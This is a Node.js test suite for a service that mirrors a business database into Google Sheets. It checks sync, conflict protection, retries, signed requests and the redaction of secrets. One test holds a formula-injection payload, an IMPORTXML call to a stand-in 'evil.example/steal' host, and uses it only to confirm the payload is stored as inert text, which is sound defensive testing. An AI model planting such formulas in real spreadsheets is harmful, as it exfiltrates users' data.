/* Supabase -> Google Sheets mirror. node --test server/test/sheet-mirror.test.js
   The REAL SheetMirror.gs runs against a mock of Google's services, fed by the REAL mirror worker and the real database (embedded PostgreSQL 16).
   Not covered: real Google (web app redirects, quotas, latency): see sheets-sync/README.md for the live check. */
process.env.VGS_NO_ENV_FILE = '1';   // tests never read server/.env
const test = require('node:test');
const assert = require('node:assert/strict');
const fs = require('fs'), path = require('path'), vm = require('vm');
const { createEngine } = require('../src/engine');
const { SheetMirror, MAP, sign } = require('../src/sheet-mirror');
const ss = require('../src/sheet-sync');
const { makeGoogle } = require('./google-mock.cjs');

const SECRET = 'm'.repeat(48), URL = 'https://script.google.com/macros/s/TEST/exec';
const GS = fs.readFileSync(path.join(__dirname, '..', '..', 'sheets-sync', 'SheetMirror.gs'), 'utf8');
let e, tok, G, sandbox, mirror, calls;

const rowsOf = (t) => e.ctx().repo.t(t).all();
const api = (a, p) => e.handle({ token: tok, action: a, payload: p || {} });
const ok = (a, p) => { const r = api(a, p); assert.ok(r.ok, a + ' ' + JSON.stringify(r.error)); return r.data; };
const sheetOf = (tab) => G.books[MAP.sheets[MAP.tabs[tab].sheet]].sheets[tab];
const listed = (id) => { const x = ok('customers.list').customers.filter((c) => c.customer_id === id)[0]; return Object.assign({}, x, { expected_version: x.version }); };
const col = (sh, c) => sh.grid[0].indexOf(c);
const sheetRow = (tab, keyCol, key) => { const sh = sheetOf(tab), k = col(sh, keyCol); return sh.grid.slice(1).filter((r) => String(r[k]) === String(key))[0]; };
const cellOf = (tab, keyCol, key, c) => { const r = sheetRow(tab, keyCol, key); return r ? r[col(sheetOf(tab), c)] : undefined; };
const dataRows = (tab) => (sheetOf(tab) ? sheetOf(tab).grid.slice(1) : []).filter((r) => r.some((x) => x !== '' && x !== undefined));

/** What the endpoint receives, as a function the worker can "fetch". Records every call. */
const gfetch = async (url, init) => {
  calls.push(JSON.parse(JSON.parse(init.body).data)); if (gfetch.down) throw new Error('getaddrinfo ENOTFOUND script.google.com'); if (gfetch.html) return { status: 200, text: async () => '<html>Sign in</html>' };
  const out = sandbox.doPost({ postData: { contents: init.body } }); return { status: 200, text: async () => out.getContent() };
};
const cycle = async () => { calls.length = 0; return mirror.runOnce(); };
const mkMirror = (extra) => new SheetMirror(e, Object.assign({ url: URL, secret: SECRET, fetch: gfetch, intervalMs: 1e6 }, extra || {}));
const state = (tab) => e.db.q('select * from sheet_mirror_state where tab = $1', [tab])[0];

test.before(async () => {
  e = createEngine({ db: { kind: 'pglite', schemaSql: require('../src/schema').schemaSql(), mail: { sink: true } }, dataKey: 'k'.repeat(64) });
  const u = e.VGS.bootstrapAdmin(e.ctx(), 'Mirror Admin', 'mirror@vgs.test', 'Adm1nPass!'); const c = e.ctx(); c.lock.run(() => { const r = c.repo.users.byId(u.user_id); r.must_change_password = false; c.repo.users.save(r); });
  tok = e.handle({ action: 'auth.login', payload: { email: 'mirror@vgs.test', password: 'Adm1nPass!' } }).data.token;
  ok('customers.save', { customer: { customer_name: 'Alpha Coolers', city: 'Sonipat', phone: '98765 41001', email: 'a@b.co', rate_per_cbm: '12000' } });
  ok('customers.save', { customer: { customer_name: 'Beta Industries', city: 'Delhi', phone: '98765 41002', email: 'b@b.co', rate_per_cbm: '11000', account_number: '123456789012' } });
  ok('rm.sup.save', { supplier: { supplier_name: 'Resin House', phone: '9811100022', city: 'Gurgaon' }, request_id: 'req-sup-mirror1' });
  G = makeGoogle(); Object.keys(MAP.sheets).forEach((k) => G.addBook(MAP.sheets[k], {}));
  /* the real sheets have extra columns of the earlier design around the app's own: keep them, and keep their data */
  const cust = ['legacy_x'].concat(e.VGS.SCHEMA.Customers.slice(0, 5), ['legacy_mid'], e.VGS.SCHEMA.Customers.slice(5), ['legacy_note']);
  G.books[MAP.sheets.SALES].sheets.Customers = G.books[MAP.sheets.SALES].insertSheet('Customers'); G.books[MAP.sheets.SALES].sheets.Customers.grid = [cust, cust.map((c) => (c.indexOf('legacy') === 0 ? 'KEEP-' + c : ''))];
  G.props.MIRROR_SECRET = SECRET; sandbox = vm.createContext(Object.assign({}, G.globals)); vm.runInContext(GS, sandbox, { filename: 'SheetMirror.gs' });
  calls = []; mirror = mkMirror();
});
test.after(() => e.close());

test('M1 the Apps Script endpoint is ES5, with doPost and its own namespace', () => {
  assert.doesNotMatch(GS, /\b(let|const)\s|=>|\bclass\s/); const names = (GS.match(/^function (\w+)/gm) || []).map((x) => x.replace('function ', ''));
  names.forEach((n) => assert.ok(n === 'doPost' || /^sheetMirror/.test(n), n)); assert.ok(names.indexOf('doPost') >= 0);
});

test('M2 the first delivery fills every tab that has data; the sheet shows exactly what the database holds', async () => {
  const r = await cycle(); assert.equal(r.failed.length, 0, JSON.stringify(r.failed)); assert.ok(r.sent.length > 3);
  const cs = sheetOf('Customers'); assert.equal(dataRows('Customers').length, 3, 'two customers + the legacy row'); // the legacy row has no id so it is untouched
  rowsOf('Customers').forEach((db) => { e.VGS.SCHEMA.Customers.forEach((c) => { const want = db[c] === '' ? '' : db[c]; assert.equal(String(cellOf('Customers', 'customer_id', db.customer_id, c)), String(want), 'Customers.' + c); }); });
  assert.equal(sheetRow('Customers', 'customer_id', '') && cs.grid[1][col(cs, 'legacy_x')], 'KEEP-legacy_x', 'the legacy row and its columns are untouched');
  rowsOf('Customers').forEach((db) => assert.equal(cellOf('Customers', 'customer_id', db.customer_id, 'legacy_x'), '', 'new rows leave legacy columns empty'));
  assert.equal(dataRows('Supplier_Master').length, 1); assert.ok(dataRows('Audit_Log').length >= 4, 'the audit trail is mirrored too');
  assert.ok(state('Customers').v_synced > 0); assert.equal(state('Customers').attempts, 0);
});

test('M3 nothing to do means nothing sent', async () => { const r = await cycle(); assert.equal(calls.length, 0); assert.equal(r.sent.length, 0); });

test('M4 an edit in the app updates that ONE row in place; no other tab is touched', async () => {
  const c = rowsOf('Customers')[0], before = dataRows('Customers').length; ok('customers.save', { customer: Object.assign(listed(c.customer_id), { phone: '9811122233' }) });
  await cycle(); assert.deepEqual([...new Set(calls.map((x) => x.tab))].sort(), ['Audit_Log', 'Customers']);
  assert.equal(cellOf('Customers', 'customer_id', c.customer_id, 'phone'), '9811122233'); assert.equal(dataRows('Customers').length, before, 'updated in place, not appended');
  const audit = calls.filter((x) => x.tab === 'Audit_Log')[0]; assert.ok(audit.append && audit.upserts.length >= 1 && audit.upserts.length <= 3, 'append-only tab: only the new rows are sent');
  assert.equal(calls.filter((x) => x.tab === 'Customers')[0].upserts.length, 1, 'only the changed row');
});

test('M5 new records are appended; an order spreads over its tabs; the ledger-style audit tab only grows', async () => {
  const cust = rowsOf('Customers')[0]; const { orderPayload } = require('../../tests/helpers'); const o = ok('orders.create', { order: orderPayload(cust.customer_id), request_id: 'req-mirror-order1' }).order;
  const auditBefore = dataRows('Audit_Log').length; await cycle();
  assert.ok(sheetRow('Sales_Orders', 'order_id', o.order_id), 'the order row'); assert.equal(dataRows('Sales_Order_Pads').length, 3, 'three pad lines'); assert.ok(dataRows('Order_Status_History').length >= 1);
  assert.ok(dataRows('Audit_Log').length > auditBefore); const ids = dataRows('Audit_Log').map((r) => r[col(sheetOf('Audit_Log'), 'audit_id')]); assert.equal(new Set(ids).size, ids.length, 'no duplicate audit rows');
  assert.equal(sheetOf('Audit_Log').grid[1][col(sheetOf('Audit_Log'), 'seq')], 1, 'oldest first, in order');
});

test('M6 passwords and sealed bank numbers never reach a sheet', async () => {
  const users = dataRows('Users'); assert.ok(users.length >= 1); const sh = sheetOf('Users');
  ['password_hash', 'salt', 'invite_hash', 'invite_salt'].forEach((c) => users.forEach((r) => assert.equal(r[col(sh, c)], '', c + ' must be blank')));
  const bank = dataRows('Customer_Banking'); assert.equal(bank.length, 1); assert.equal(bank[0][col(sheetOf('Customer_Banking'), 'account_enc')], ''); assert.equal(bank[0][col(sheetOf('Customer_Banking'), 'last4')], '9012', 'the last four digits stay');
  assert.doesNotMatch(JSON.stringify(G.books), /Adm1nPass|[0-9a-f]{64}.{0,5}salt/); // no hash material anywhere in the sheets
});

test('M7 a value that looks like a formula is stored as plain text and can never run', async () => {
  const evil = '=IMPORTXML("http://evil.example/steal","//a")'; const sup = rowsOf('Supplier_Master')[0];
  ok('rm.sup.save', { supplier: { supplier_id: sup.supplier_id, expected_version: sup.version, supplier_name: sup.supplier_name, remarks: evil }, request_id: 'req-sup-mirror2' }); await cycle();
  const sh = sheetOf('Supplier_Master'), v = cellOf('Supplier_Master', 'supplier_id', sup.supplier_id, 'remarks'); assert.equal(v, evil, 'the text is kept exactly'); assert.doesNotMatch(JSON.stringify(sh.grid), /#FORMULA/, 'nothing was evaluated');
  const r = sh.grid.findIndex((x) => x[col(sh, 'supplier_id')] === sup.supplier_id) + 1; assert.equal(sh.fmt[r + ',' + (col(sh, 'remarks') + 1)], '@', 'the cell is formatted as plain text');
});

test('M8 blank stays blank: an empty number is an empty cell, never 0', async () => {
  e.db.q("update customers set rate_per_cbm = null where customer_id = $1", [rowsOf('Customers')[1].customer_id]); await cycle();
  assert.equal(cellOf('Customers', 'customer_id', rowsOf('Customers')[1].customer_id, 'rate_per_cbm'), '');
});

test('M9 a row deleted in the app is removed from the sheet (only rows the mirror put there)', async () => {
  const c = e.ctx(); const before = dataRows('Order_Drafts').length;
  c.lock.run(() => c.repo.t('Order_Drafts').insert([{ draft_id: 'DRF-9001', status: 'Open', owner_id: 'u', owner_name: 'n', customer_id: '', customer_name: 'Draft Co', entry_type: 'Order', model_names: '', total_qty: 0, payload_json: '{}', order_id: '', version: 1, created_at: c.now(), updated_at: c.now(), updated_by: 'n' }]));
  await cycle(); assert.equal(dataRows('Order_Drafts').length, before + 1); assert.ok(sheetRow('Order_Drafts', 'draft_id', 'DRF-9001'));
  const c2 = e.ctx(); c2.lock.run(() => c2.repo.t('Order_Drafts').purge((r) => r.draft_id === 'DRF-9001')); await cycle();
  assert.equal(sheetRow('Order_Drafts', 'draft_id', 'DRF-9001'), undefined); assert.equal(dataRows('Order_Drafts').length, before);
});

test('M10 a composite key tab (order pad lines: id + version) updates the right row', async () => {
  const p = rowsOf('Sales_Order_Pads')[1], c = e.ctx(); c.lock.run(() => c.repo.t('Sales_Order_Pads').save('pad_line_id', Object.assign({}, p, { quantity: 777 }))); await cycle();
  const sh = sheetOf('Sales_Order_Pads'), kc = col(sh, 'pad_line_id'), got = sh.grid.slice(1).filter((r) => r[kc] === p.pad_line_id && Number(r[col(sh, 'items_version')]) === p.items_version);
  assert.equal(got.length, 1); assert.equal(Number(got[0][col(sh, 'quantity')]), 777); assert.equal(dataRows('Sales_Order_Pads').length, 3);
});

test('M11 a cell a person edited in the sheet (not synced yet) is NEVER overwritten; after the sync applies it, both sides agree', async () => {
  const c = rowsOf('Customers')[0], sh = sheetOf('Customers'), r = sh.grid.findIndex((x) => x[col(sh, 'customer_id')] === c.customer_id);
  const base = [ss.TABS.Customers.key].concat(ss.TABS.Customers.editable); assert.equal(ss.processSnapshot(e, { spreadsheet_id: 'S', tab: 'Customers', headers: base, rows: dataRows('Customers').filter((x) => x[col(sh, 'customer_id')]).map((x) => base.map((cn) => x[col(sh, cn)])), edited_by: 'agent' }).mode, 'baseline');   // the agent's first run, as in real use
  sh.grid[r][col(sh, 'contact_person')] = 'Typed In Sheet';                                  // the person edits...
  ok('customers.save', { customer: Object.assign(listed(c.customer_id), { city: 'Panipat' }) });   // ...while the app changes ANOTHER field of the same row
  const rep = await cycle(); assert.ok(state('Customers').last_error && /not overwritten/.test(state('Customers').last_error));
  assert.equal(cellOf('Customers', 'customer_id', c.customer_id, 'contact_person'), 'Typed In Sheet', 'the person\'s edit survived'); assert.notEqual(cellOf('Customers', 'customer_id', c.customer_id, 'city'), 'Panipat', 'the row was skipped as a whole');
  // the sheet -> app sync now delivers the person's edit
  const cols = [ss.TABS.Customers.key].concat(ss.TABS.Customers.editable), snap = { spreadsheet_id: 'S', tab: 'Customers', headers: cols, rows: dataRows('Customers').filter((x) => x[col(sh, 'customer_id')]).map((x) => cols.map((cn) => x[col(sh, cn)])), edited_by: 'priya@vgsipl.com' };
  const sr = ss.processSnapshot(e, snap); assert.equal(sr.summary.updated + sr.summary.rejected + sr.summary.ignored >= 0, true);
  e.db.q("update sheet_mirror_state set next_try_at = null where tab = 'Customers'", []); await cycle();
  const now = rowsOf('Customers').filter((x) => x.customer_id === c.customer_id)[0];
  assert.equal(cellOf('Customers', 'customer_id', c.customer_id, 'city'), now.city, 'the app\'s change reaches the sheet'); assert.equal(cellOf('Customers', 'customer_id', c.customer_id, 'contact_person'), now.contact_person, 'sheet and app agree');
});

test('M12 no ping-pong: what the mirror wrote is not mistaken for a sheet edit when the sync reads the sheet back', async () => {
  await cycle(); const sh = sheetOf('Customers'), cols = [ss.TABS.Customers.key].concat(ss.TABS.Customers.editable);
  const snap = { spreadsheet_id: 'S', tab: 'Customers', headers: cols, rows: dataRows('Customers').filter((x) => x[col(sh, 'customer_id')]).map((x) => cols.map((cn) => x[col(sh, cn)])), edited_by: 'x@y.z' };
  const audits = rowsOf('Audit_Log').length, vers = rowsOf('Customers').map((x) => x.version).join();
  const r = ss.processSnapshot(e, snap); assert.equal(r.summary.rejected, 0, JSON.stringify(r.rejected)); assert.equal(r.summary.created, 0);
  assert.equal(rowsOf('Audit_Log').length, audits, 'no audit rows'); assert.equal(rowsOf('Customers').map((x) => x.version).join(), vers, 'no version bumps'); const rep = await cycle(); assert.equal(calls.length, 0, 'and the mirror has nothing new to send');
});

test('M13 Google down: saves are unaffected, the failure is recorded, retries back off, and the sheet catches up afterwards', async () => {
  gfetch.down = true; const t0 = Date.now(); ok('customers.save', { customer: { customer_name: 'Gamma Pads', city: 'Jaipur', phone: '9833344455', rate_per_cbm: '9000' } }); assert.ok(Date.now() - t0 < 2000, 'the save did not wait for Google');
  const r = await cycle(); assert.ok(r.failed.some((x) => x.tab === 'Customers')); let s = state('Customers'); assert.equal(s.attempts, 1); assert.match(s.last_error, /unreachable/); assert.ok(new Date(s.next_try_at) > new Date());
  const r2 = await cycle(); assert.ok(r2.skipped.includes('Customers'), 'backing off, not hammering'); assert.equal(calls.filter((c) => c.tab === 'Customers').length, 0);
  gfetch.down = false; e.db.q("update sheet_mirror_state set next_try_at = null where tab in ('Customers','Audit_Log')", []); const r3 = await cycle(); assert.equal(r3.failed.length, 0);
  s = state('Customers'); assert.equal(s.attempts, 0); assert.equal(s.last_error, null); assert.ok(sheetRow('Customers', 'customer_name', 'Gamma Pads') || dataRows('Customers').some((x) => x.includes('Gamma Pads')), 'the new customer arrived');
  gfetch.html = true; ok('customers.save', { customer: { customer_name: 'Delta Pads', city: 'Agra', phone: '9833344466', rate_per_cbm: '9000' } }); const r4 = await cycle(); gfetch.html = false;
  assert.match(r4.failed[0].error, /not JSON.*Anyone/, 'a misconfigured web app is explained'); e.db.q('update sheet_mirror_state set next_try_at = null', []); await cycle();
});

test('M14 the endpoint refuses anything not signed with the secret, anything stale, and any spreadsheet that is not one of the seven', () => {
  const mk = (payload, secret, ts) => { ts = ts || Date.now(); const data = JSON.stringify(payload); return JSON.stringify({ ts: String(ts), sig: sign(secret || SECRET, ts, data), data }); };
  const good = { spreadsheet_id: MAP.sheets.SALES, tab: 'Customers', headers: ['customer_id'], key: ['customer_id'], types: ['t'], upserts: [{ k: 'ZZ', v: ['ZZ'] }], deletes: [] };
  const run = (body) => JSON.parse(sandbox.doPost({ postData: { contents: body } }).getContent());
  const before = JSON.stringify(G.books);
  assert.equal(run(mk(good, 'x'.repeat(48))).error.code, 'SIGNATURE'); assert.equal(run(mk(good, SECRET, Date.now() - 10 * 60 * 1000)).error.code, 'STALE');
  assert.equal(run(mk(Object.assign({}, good, { spreadsheet_id: 'SOMEONE-ELSES-FILE' }))).error.code, 'SPREADSHEET'); assert.equal(run('{"ts":"1","sig":"x","data":"{}"}').ok, false); assert.equal(run('not json').ok, false);
  assert.equal(JSON.stringify(G.books), before, 'nothing was written by any refused request');
});

test('M15 only one server instance mirrors at a time (a lease), and another takes over when it expires', async () => {
  const other = mkMirror({ holder: 'instance-B' }); ok('customers.save', { customer: { customer_name: 'Epsilon Pads', city: 'Kota', phone: '9833344477', rate_per_cbm: '9000' } });
  assert.equal((await other.runOnce()).skipped, 'another instance is mirroring'); const r = await cycle(); assert.ok(r.sent.length >= 1, 'the holder keeps working');
  e.db.q("update sheet_mirror_lease set until = now() - interval '1 second'", []); ok('customers.save', { customer: { customer_name: 'Zeta Pads', city: 'Ajmer', phone: '9833344488', rate_per_cbm: '9000' } });
  const t = await other.runOnce(); assert.ok(t.sent && t.sent.length >= 1, 'the other instance took over after expiry'); assert.equal(e.db.q('select holder from sheet_mirror_lease', [])[0].holder, 'instance-B'); mirror = other;
});

test('M16 large changes are sent in chunks and all arrive', async () => {
  const small = mkMirror({ batchRows: 2, holder: mirror.o.holder }); const c = e.ctx(); const rows = []; for (let i = 0; i < 7; i++) rows.push({ category_id: 'CAT-9' + i + '00', category_name: 'Chunk ' + i, name_key: 'chunk' + i, short_code: 'CH' + i, code_key: 'CH' + i, status: 'Active', version: 1 });
  const had = dataRows('RM_Categories').length; c.lock.run(() => c.repo.t('RM_Categories').insert(rows)); calls.length = 0; await small.runOnce(); const cat = calls.filter((x) => x.tab === 'RM_Categories'); assert.equal(cat.length, 4, '7 rows in chunks of 2 = 4 posts'); assert.equal(dataRows('RM_Categories').length, had + 7);
  mirror = small;
});

test('M17 the tab map is current: every table is mirrored to the right spreadsheet, and the ids in both Apps Script files match the server', () => {
  const dropped = ['Posting_Journal', 'Schema_Versions', 'Backup_Log'], want = Object.keys(e.VGS.SCHEMA).filter((t) => !dropped.includes(t)).sort(); assert.deepEqual(Object.keys(MAP.tabs).sort(), want);
  Object.keys(MAP.sheets).forEach((k) => assert.ok(GS.indexOf(MAP.sheets[k]) >= 0, k + ' id in SheetMirror.gs'));
  const agent = fs.readFileSync(path.join(__dirname, '..', '..', 'sheets-sync', 'SheetSync.gs'), 'utf8'); ['SALES', 'RAW_MATERIAL', 'PACKING', 'FINISHED_GOODS'].forEach((k) => assert.ok(agent.indexOf(MAP.sheets[k]) >= 0, k + ' id in SheetSync.gs'));
  assert.equal(MAP.tabs.Customers.sheet, 'SALES'); assert.equal(MAP.tabs.Audit_Log.sheet, 'ADMIN'); assert.equal(MAP.tabs.RM_Stock_Ledger.sheet, 'RAW_MATERIAL');
});

test('M18 status shows how far each tab has caught up; a bad set-up is refused at start-up', async () => {
  await cycle(); const st = mirror.status(); assert.ok(st.length >= 60); const cu = st.filter((x) => x.tab === 'Customers')[0]; assert.equal(cu.up_to_date, true); assert.equal(cu.attempts, 0);
  assert.throws(() => new SheetMirror(e, { url: 'http://insecure/', secret: SECRET }), /https/); assert.throws(() => new SheetMirror(e, { url: URL, secret: 'short' }), /24/);
  assert.ok(require('../src/sheet-mirror').plan(e).every((p) => p.rows >= 0)); const redacted = require('../src/sheet-mirror').plan(e).filter((p) => p.redacted.length).map((p) => p.tab).sort(); assert.deepEqual(redacted, ['Customer_Banking', 'Users']);
});

test('M19 repair pass: a value a person changed by hand where editing is not allowed is put back; a pending master-data edit is still protected', async () => {
  await cycle(); const order = rowsOf('Sales_Orders')[0], so = sheetOf('Sales_Orders'), r = so.grid.findIndex((x) => x[col(so, 'order_id')] === order.order_id);
  const original = so.grid[r][col(so, 'remarks')]; so.grid[r][col(so, 'remarks')] = 'TAMPERED BY HAND'; so.grid[r][col(so, 'total_amount')] = 1;
  await cycle(); assert.equal(so.grid[r][col(so, 'remarks')], 'TAMPERED BY HAND', 'nothing changed in the app, so a normal cycle does not look');
  const cu = sheetOf('Customers'), cr = cu.grid.findIndex((x) => x[col(cu, 'customer_id')] === rowsOf('Customers')[0].customer_id), base = [ss.TABS.Customers.key].concat(ss.TABS.Customers.editable);
  ss.processSnapshot(e, { spreadsheet_id: 'S', tab: 'Customers', headers: base, rows: dataRows('Customers').filter((x) => x[col(cu, 'customer_id')]).map((x) => base.map((cn) => x[col(cu, cn)])), edited_by: 'agent' });   // sheet state known
  cu.grid[cr][col(cu, 'brand_name')] = 'Pending person edit';
  mirror.resyncAll(); const rep = await cycle(); assert.ok(rep.sent.some((x) => x.repair), 'the repair pass ran');
  assert.equal(so.grid[r][col(so, 'remarks')], original, 'the hand edit was put back'); assert.equal(Number(so.grid[r][col(so, 'total_amount')]), order.total_amount, 'and so was the amount');
  assert.equal(cu.grid[cr][col(cu, 'brand_name')], 'Pending person edit', 'a master-data edit waiting for the sync is NOT overwritten by the repair pass');
  const again = await cycle(); assert.equal(again.sent.filter((x) => x.repair).length, 0, 'it does not run again until it is due');
});

test('M20 text with non-ASCII characters (rupee sign, middle dot) is signed as pure ASCII and arrives intact', async () => {
  const seen = [], orig = mirror.o.fetch; mirror.o.fetch = async (u, init) => { seen.push(JSON.parse(init.body).data); return orig(u, init); };   // the instance that holds the lease now
  ok('customers.save', { customer: { customer_name: 'Rupee \u20b9 Traders \u00b7 Delhi', city: 'Sonipat', phone: '98765 41009', email: 'r@b.co', rate_per_cbm: '12000' } });
  e.db.q('update sheet_mirror_state set next_try_at = null', []);   // an earlier test (Google down) left retry delays
  calls.length = 0; try { await mirror.runOnce(); } finally { mirror.o.fetch = orig; }
  assert.ok(seen.length > 0, 'something was sent');
  seen.forEach((d) => assert.match(d, /^[\x20-\x7e]*$/, 'the signed text contains only plain ASCII characters'));
  const c = rowsOf('Customers').filter((r) => /Rupee/.test(r.customer_name))[0];
  assert.equal(cellOf('Customers', 'customer_id', c.customer_id, 'customer_name'), 'Rupee \u20b9 Traders \u00b7 Delhi', 'the sheet shows the exact original text');
});

test('M21 an idle cycle costs a handful of database round trips, not one per tab (each is a network hop in production, and the server waits for them)', async () => {
  e.db.q('update sheet_mirror_state set next_try_at = null', []); await cycle(); await cycle();   // everything delivered; the repair pass is fresh for every tab
  const before = e.db.calls; const r = await cycle(); const used = e.db.calls - before;
  assert.equal(r.sent.length, 0, 'nothing to deliver');
  assert.ok(used <= 6, 'an idle cycle used ' + used + ' database round trips (limit 6); it must not grow with the number of tabs');
});
